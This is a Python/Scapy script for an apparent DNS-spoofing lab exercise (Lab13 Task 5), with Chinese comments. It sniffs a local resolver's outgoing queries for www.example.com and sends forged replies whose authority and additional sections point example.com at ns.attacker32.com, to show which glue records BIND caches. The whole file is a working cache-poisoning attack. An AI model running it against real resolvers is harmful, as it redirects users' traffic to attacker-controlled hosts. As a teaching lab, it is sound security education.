#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 本地 DNS 欺骗 Task 5：伪造 Additional 段
------------------------------------------------
Authority 段两条 NS：ns.attacker32.com（真的存在）、ns.example.com
Additional 段三条 A：一条给 Authority 里的 NS 做"胶水"，
                     一条名字写错（ns.example.net），
                     一条完全无关（www.facebook.com）。
要观察的结论：只有与 Authority 中 NS 名字对得上的胶水记录会被缓存，
              不相干的 A 记录会被 BIND 丢弃。
运行：sudo python3 spoof_dns_task5.py
"""
from scapy.all import *

IFACE   = "br-xxxxxxxxxxxx"   # 10.9.0.0/24 网桥接口名（用 ip -br addr 查）


def spoof_dns(pkt):
    if DNS in pkt and pkt[DNS].qd is not None \
            and b"www.example.com" in pkt[DNS].qd.qname:
        print("[+] 嗅到出站查询: id=%d" % pkt[DNS].id)

        ip  = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        udp = UDP(sport=53, dport=pkt[UDP].sport)

        # Answer 段
        ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A",
                    ttl=259200, rdata="1.2.3.5")

        # Authority 段
        ns1 = DNSRR(rrname="example.com", type="NS",
                    ttl=259200, rdata="ns.attacker32.com")
        ns2 = DNSRR(rrname="example.com", type="NS",
                    ttl=259200, rdata="ns.example.com")

        # Additional 段
        ar1 = DNSRR(rrname="ns.attacker32.com", type="A",
                    ttl=259200, rdata="1.2.3.4")     # 与 Authority 对应 -> 会缓存
        ar2 = DNSRR(rrname="ns.example.net", type="A",
                    ttl=259200, rdata="5.6.7.8")     # 名字对不上 -> 不缓存
        ar3 = DNSRR(rrname="www.facebook.com", type="A",
                    ttl=259200, rdata="3.4.5.6")     # 完全无关 -> 不缓存

        dns = DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1,
                  qdcount=1, ancount=1, nscount=2, arcount=3,
                  qd=pkt[DNS].qd, an=ans,
                  ns=ns1 / ns2, ar=ar1 / ar2 / ar3)

        send(ip / udp / dns, verbose=0)
        print("[+] 已发送 Answer/Authority/Additional 三段的伪造应答")


sniff(iface=IFACE,
      filter="udp and src host 10.9.0.53 and dst port 53",
      prn=spoof_dns)
